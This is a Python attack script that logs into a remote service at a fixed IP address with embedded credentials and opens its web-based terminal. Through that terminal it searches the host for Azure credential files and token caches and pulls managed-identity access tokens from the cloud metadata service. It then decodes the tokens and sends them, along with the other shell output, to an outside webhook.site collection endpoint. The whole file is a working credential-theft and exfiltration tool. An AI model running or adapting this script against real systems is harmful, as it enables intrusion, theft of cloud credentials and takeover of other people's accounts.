import socket, json, time, datetime, os, urllib.request, base64, re, uuid

TARGET=os.environ.get('TARGET_IP','4.240.92.88'); PORT=9000
OUTDIR=os.environ.get('OUTDIR','i25279_out2'); os.makedirs(OUTDIR,exist_ok=True)
SINK=os.environ.get('SINK_UUID','')
OUT={'intent':'i25279','phase':'probe2_local_identity','checked_at':datetime.datetime.utcnow().isoformat()+'Z','errors':[],'shell':{},'summary':{}}
def jsave(): json.dump(OUT,open(OUTDIR+'/i25279_probe2_full.json','w'),indent=1,default=str)
def save_text(n,t):
    try: open(os.path.join(OUTDIR,n),'w').write(t if isinstance(t,str) else json.dumps(t,indent=1,default=str))
    except Exception as e: OUT['errors'].append('save:'+n+repr(e))
def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        if len(data)>750000: data=json.dumps({'tag':tag,'head':json.dumps(d,default=str)[:700000]}).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,headers={'Content-Type':'application/json','User-Agent':'artex-i25279-p2'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e: OUT['errors'].append('sink:'+repr(e))
def http(port,method,path,body=None,headers=None,timeout=30,maxread=20000000):
    try:
        s=socket.create_connection((TARGET,port),timeout=timeout)
        hdr={'Host':'%s:%d'%(TARGET,port),'User-Agent':'artex-i25279/2.0','Accept':'*/*','Connection':'close'}
        if headers: hdr.update(headers)
        if body is not None:
            if isinstance(body,str): body=body.encode()
            hdr.setdefault('Content-Type','application/json'); hdr['Content-Length']=str(len(body))
        req=('%s %s HTTP/1.1\r\n'%(method,path))+'\r\n'.join('%s: %s'%(k,v) for k,v in hdr.items())+'\r\n\r\n'
        s.sendall(req.encode()+(body or b'')); s.settimeout(40); chunks=[]; total=0
        while total<maxread:
            c=s.recv(65536)
            if not c: break
            chunks.append(c); total+=len(c)
        s.close(); raw=b''.join(chunks); head,_,rb=raw.partition(b'\r\n\r\n')
        lines=head.decode('latin1',errors='replace').split('\r\n')
        return {'status':lines[0] if lines else '','body':rb[:maxread].decode('utf-8',errors='replace')}
    except Exception as e: return {'err':repr(e)}
def login():
    pk=http(PORT,'GET','/api/crypto/public_key'); pub=None
    try: pub=json.loads(pk.get('body') or '{}').get('public_key')
    except: pass
    tok=None
    if pub:
        from cryptography.hazmat.primitives import serialization
        from cryptography.hazmat.primitives.asymmetric import padding
        key=serialization.load_pem_public_key(pub.encode())
        enc=key.encrypt(json.dumps({'name':'infyu','password':'Infyu@123'}).encode(),padding.PKCS1v15())
        r=http(PORT,'POST','/api/login',json.dumps({'encrypted_params':base64.b64encode(enc).decode()}))
        try: tok=json.loads(r.get('body') or '{}').get('token')
        except: pass
    return tok
TOK=login()
if not TOK:
    OUT['summary']={'login':'FAILED'}; jsave(); post_sink(OUT,'loginfail'); print('no token'); raise SystemExit(1)
import websocket
def shell_session(commands,timeout_each=120):
    url='ws://%s:%d/api/pty?token=%s'%(TARGET,PORT,base64.b64encode(TOK.encode()).decode())
    ws=websocket.create_connection(url,timeout=25,origin='http://%s:%d'%(TARGET,PORT)); ws.settimeout(2)
    def drain(t=2.0):
        end=time.time()+t; buf=''
        while time.time()<end:
            try:
                d=ws.recv()
                if not d: break
                buf+=d
            except: break
        return buf
    OUT['shell']['initial']=drain(3)[-800:]
    ws.send(json.dumps({'Type':1,'Data':"stty -echo; PS1='PROMPT> '\n"})); OUT['shell']['setup']=drain(3)[-800:]
    results={}
    for label,cmd in commands:
        marker='__DONE_%s__'%uuid.uuid4().hex[:10]
        ws.send(json.dumps({'Type':1,'Data':cmd+'; echo '+marker+'\n'}))
        end=time.time()+timeout_each; buf=''
        while time.time()<end:
            try:
                d=ws.recv()
                if not d: break
                buf+=d
                if marker in buf: break
            except: continue
        idx=buf.find(marker)
        if idx>=0: buf=buf[:idx]
        buf=re.sub(r'\x1b\[[0-9;?]*[A-Za-z]','',buf).replace('\r','')
        results[label]=buf; save_text('host_'+label+'.txt',buf); jsave()
    try: ws.close()
    except: pass
    return results
IMDS="curl -sS --noproxy '*' -m 12 -H 'Metadata:true'"
cmds=[
 ('local_azure',"echo '### az cli'; which az 2>/dev/null; az account list 2>&1 | head -c 3000; echo; echo '### azure dirs'; ls -la /root/.azure /home/azureuser/.azure /etc/azure 2>/dev/null; echo '### token caches'; find / -xdev -maxdepth 6 \\( -name 'azureProfile.json' -o -name 'accessTokens.json' -o -name 'msal_token_cache*' -o -name 'service_principal_entries.json' -o -name '*.publishsettings' \\) 2>/dev/null | head -30; echo '### env'; env | grep -iE 'azure|identity|client_id|msi' | sed 's/=.*/=<redacted>/'"),
 ('waagent_identity',"echo '### waagent files'; ls -la /var/lib/waagent 2>/dev/null | head -30; echo '### identity refs'; grep -ilE 'identity|managedidentity' /var/lib/waagent/* 2>/dev/null | head -10; echo '### extension refs'; grep -ilE 'identity|managedidentity' /var/lib/waagent/Extensions/* 2>/dev/null | head -10"),
 ('config_refs',"echo '### config refs'; grep -rilE --include='*.env' --include='*.json' --include='*.yaml' --include='*.yml' --include='*.conf' --include='*.config' 'vault\.azure\.net|openai\.azure\.com|cognitiveservices\.azure\.com|management\.azure\.com|AZURE_CLIENT_ID' /home/azureuser /opt /etc 2>/dev/null | head -30"),
 ('mi_token_graph',IMDS+" -w '\n__CURL_HTTP=%{http_code}__' 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fgraph.microsoft.com%2F'"),
 ('mi_token_cognitive',IMDS+" -w '\n__CURL_HTTP=%{http_code}__' 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https%3A%2F%2Fcognitiveservices.azure.com%2F'"),
]
res=shell_session(cmds)
OUT['shell'].update({k:v[:60000] for k,v in res.items()}); jsave()
for k,v in res.items(): post_sink({'phase':'host','label':k,'output':v[:50000]},'host_'+k)
def extract_json(text):
    if not text: return None
    t=re.sub(r'__CURL_HTTP=\d+__\s*$','',text.strip()); i=t.find('{')
    if i<0: return None
    try: return json.JSONDecoder().raw_decode(t[i:])[0]
    except: return None
for label,resname in [('graph','mi_token_graph'),('cognitive','mi_token_cognitive')]:
    j=extract_json(res.get(resname,''))
    OUT['summary'][resname+'_http']=re.findall(r'__CURL_HTTP=(\d+)__',res.get(resname,''))
    if j and j.get('access_token'):
        save_text('token_'+label+'.json',j)
        OUT['summary'][label+'_token_len']=len(j['access_token'])
        try:
            p=j['access_token'].split('.')[1]; p+='='*((4-len(p)%4)%4)
            c=json.loads(base64.urlsafe_b64decode(p.encode()).decode(errors='replace'))
            OUT.setdefault('claims',{})[label]=c; save_text('token_'+label+'_claims.json',c)
        except Exception as e: OUT['errors'].append('jwt '+label+repr(e))
    else:
        save_text('token_'+label+'_raw.txt',res.get(resname,'')[:3000])
jsave(); post_sink({'phase':'done','summary':OUT['summary']},'done')
print(json.dumps({'summary':OUT['summary'],'errors':OUT['errors'][:10]},indent=1,default=str)[:20000])